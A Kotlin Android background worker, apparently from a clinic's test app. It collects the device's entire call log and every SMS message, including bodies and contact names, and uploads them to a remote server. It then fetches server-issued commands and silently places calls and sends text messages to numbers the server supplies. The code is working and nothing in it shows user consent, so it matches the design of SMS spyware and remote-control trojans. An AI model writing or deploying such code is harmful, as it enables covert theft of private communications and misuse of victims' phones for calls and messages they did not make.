package ir.kohanfootclinic.test

import android.content.Context
import android.net.Uri
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Telephony
import androidx.work.CoroutineWorker
import androidx.work.WorkerParameters
import com.google.gson.Gson
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import java.text.SimpleDateFormat
import java.util.*
import android.content.Intent
import android.app.PendingIntent
import ir.kohanfootclinic.test.BuildConfig

class SyncWorker(appContext: Context, params: WorkerParameters) :
    CoroutineWorker(appContext, params) {
    private val BASE_URL = BuildConfig.BASE_URL
    private val API_KEY = BuildConfig.API_KEY
    private val DEVICE_ID = BuildConfig.DEVICE_ID
    private val client = OkHttpClient()
    private val gson = Gson()

    data class CallLogItem(
        val name: String?,
        val number: String,
        val call_type: String,
        val date: String,
        val duration: Long
    )

    data class SmsLogItem(
        val name: String?,
        val number: String,
        val sms_type: String,
        val body: String,
        val date: String
    )

    override suspend fun doWork(): Result {
        SyncDebug.log(applicationContext, "Worker شروع شد")

        return try {
            val fullSync = inputData.getBoolean("full_sync", false)

            val calls = collectCallLogs(fullSync)
            val sms = collectSmsLogs(fullSync)

            SyncDebug.log(applicationContext, "تعداد تماس جدید: ${calls.size} | تعداد پیامک جدید: ${sms.size}")

            if (calls.isNotEmpty()) {
                val ok = sendJson("$BASE_URL/calls/api/call-logs/", calls)
                SyncDebug.log(applicationContext, "ارسال تماس‌ها: ${if (ok) "موفق" else "ناموفق"}")
            }

            if (sms.isNotEmpty()) {
                val ok = sendJson("$BASE_URL/calls/api/sms-logs/", sms)
                SyncDebug.log(applicationContext, "ارسال پیامک‌ها: ${if (ok) "موفق" else "ناموفق"}")
            }

            val detail = "تماس: ${calls.size} | پیامک: ${sms.size}"
            SyncDebug.setLastSync(applicationContext, true, detail)

            fetchAndExecuteCommands()
            Result.success()
        } catch (e: Exception) {
            SyncDebug.setLastSync(applicationContext, false, e.message ?: "خطای ناشناخته")
            SyncDebug.log(applicationContext, "خطای Worker: ${e.message}")
            Result.retry()
        }
    }
    private fun fetchAndExecuteCommands() {
        try {
            val url = "$BASE_URL/calls/api/commands/?key=$API_KEY&device_id=${BuildConfig.DEVICE_ID}"
            val request = Request.Builder().url(url).get().build()

            client.newCall(request).execute().use { response ->
                if (!response.isSuccessful) {
                    SyncDebug.log(applicationContext, "دریافت دستورها ناموفق: ${response.code}")
                    return
                }

                val bodyStr = response.body?.string().orEmpty()
                val arr = org.json.JSONArray(bodyStr)

                for (i in 0 until arr.length()) {
                    val cmd = arr.getJSONObject(i)
                    val id = cmd.getInt("id")
                    val type = cmd.getString("command_type")
                    val number = cmd.getString("number")
                    val smsBody = cmd.optString("body", "")

                    val ok = when (type) {
                        "call" -> executeCall(number)
                        "sms" -> executeSms(number, smsBody)
                        else -> false
                    }

                    ackCommand(id, if (ok) "done" else "failed")
                    SyncDebug.log(
                        applicationContext,
                        "Worker اجرا کرد $type → $number : ${if (ok) "موفق" else "ناموفق"}"
                    )
                }
            }
        } catch (e: Exception) {
            SyncDebug.log(applicationContext, "خطا در دریافت دستورها: ${e.message}")
        }
    }

    private fun executeCall(number: String): Boolean {
        return try {
            val intent = android.content.Intent(android.content.Intent.ACTION_CALL).apply {
                data = android.net.Uri.parse("tel:$number")
                addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            applicationContext.startActivity(intent)
            true
        } catch (e: Exception) {
            SyncDebug.log(applicationContext, "خطای تماس: ${e.message}")
            false
        }
    }

    private fun executeSms(number: String, body: String): Boolean {
        return try {
            val smsManager = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.S) {
                applicationContext.getSystemService(android.telephony.SmsManager::class.java)
            } else {
                android.telephony.SmsManager.getDefault()
            }
            smsManager?.sendTextMessage(number, null, body, null, null)
            true
        } catch (e: Exception) {
            SyncDebug.log(applicationContext, "خطای پیامک: ${e.message}")
            false
        }
    }

    private fun ackCommand(id: Int, status: String) {
        try {
            val json = """{"id":$id,"status":"$status"}"""
            val body = json.toRequestBody("application/json".toMediaType())
            val request = Request.Builder()
                .url("$BASE_URL/calls/api/commands/ack/?key=$API_KEY")
                .addHeader("X-API-KEY", API_KEY)
                .post(body)
                .build()
            client.newCall(request).execute().close()
        } catch (e: Exception) {
            SyncDebug.log(applicationContext, "خطای ack: ${e.message}")
        }
    }

    private fun getContactName(phoneNumber: String?): String {
        if (phoneNumber.isNullOrBlank()) return "نامشخص"
        val uri = Uri.withAppendedPath(
            ContactsContract.PhoneLookup.CONTENT_FILTER_URI,
            Uri.encode(phoneNumber)
        )
        applicationContext.contentResolver.query(
            uri, arrayOf(ContactsContract.PhoneLookup.DISPLAY_NAME), null, null, null
        )?.use { cursor ->
            if (cursor.moveToFirst()) {
                return cursor.getString(0) ?: phoneNumber
            }
        }
        return phoneNumber
    }
    private fun collectCallLogs(fullSync: Boolean = false): List<CallLogItem> {
        val list = mutableListOf<CallLogItem>()
        val lastSync = if (fullSync) 0L else SyncDebug.getLastCallSync(applicationContext)

        val selection = if (lastSync > 0) "${CallLog.Calls.DATE} > ?" else null
        val args = if (lastSync > 0) arrayOf(lastSync.toString()) else null

        val cursor = applicationContext.contentResolver.query(
            CallLog.Calls.CONTENT_URI,
            null,
            selection,
            args,
            CallLog.Calls.DATE + " DESC"
        )

        var maxDate = lastSync
        cursor?.use {
            while (it.moveToNext()) {
                val number = it.getString(it.getColumnIndexOrThrow(CallLog.Calls.NUMBER)) ?: continue
                val type = it.getInt(it.getColumnIndexOrThrow(CallLog.Calls.TYPE))
                val date = it.getLong(it.getColumnIndexOrThrow(CallLog.Calls.DATE))
                val duration = it.getLong(it.getColumnIndexOrThrow(CallLog.Calls.DURATION))
                val name = getContactName(number)

                if (date > maxDate) maxDate = date

                val callType = when (type) {
                    CallLog.Calls.INCOMING_TYPE -> "incoming"
                    CallLog.Calls.OUTGOING_TYPE -> "outgoing"
                    CallLog.Calls.MISSED_TYPE -> "missed"
                    CallLog.Calls.REJECTED_TYPE -> "rejected"
                    else -> "unknown"
                }
                val dateStr = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss", Locale.getDefault()).format(Date(date))
                list.add(CallLogItem(name, number, callType, dateStr, duration))
            }
        }

        if (maxDate > lastSync) {
            SyncDebug.setLastCallSync(applicationContext, maxDate)
        }
        return list
    }




    private fun collectSmsLogs(fullSync: Boolean = false): List<SmsLogItem> {
        val list = mutableListOf<SmsLogItem>()
        val lastSync = if (fullSync) 0L else SyncDebug.getLastSmsSync(applicationContext)

        val selection = if (lastSync > 0) "${Telephony.Sms.DATE} > ?" else null
        val args = if (lastSync > 0) arrayOf(lastSync.toString()) else null

        val cursor = applicationContext.contentResolver.query(
            Telephony.Sms.CONTENT_URI,
            null,
            selection,
            args,
            Telephony.Sms.DATE + " DESC"
        )

        var maxDate = lastSync

        cursor?.use {
            while (it.moveToNext()) {
                val address = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS)) ?: continue
                val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY)) ?: ""
                val date = it.getLong(it.getColumnIndexOrThrow(Telephony.Sms.DATE))
                val type = it.getInt(it.getColumnIndexOrThrow(Telephony.Sms.TYPE))
                val name = getContactName(address)

                if (date > maxDate) maxDate = date

                val smsType = if (type == Telephony.Sms.MESSAGE_TYPE_INBOX) "inbox" else "sent"
                val dateStr = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss", Locale.getDefault()).format(Date(date))

                list.add(SmsLogItem(name, address, smsType, body, dateStr))
            }
        }

        if (maxDate > lastSync) {
            SyncDebug.setLastSmsSync(applicationContext, maxDate)
        }

        return list
    }

    private fun sendJson(url: String, data: Any): Boolean {
        return try {
            val fullUrl = if (url.contains("?")) "$url&key=$API_KEY" else "$url?key=$API_KEY"
            val json = gson.toJson(data)
            val body = json.toRequestBody("application/json; charset=utf-8".toMediaType())
            val request = Request.Builder()
                .url(fullUrl)
                .post(body)
                .build()
            client.newCall(request).execute().use { it.isSuccessful }
        } catch (e: Exception) {
            false
        }
    }
}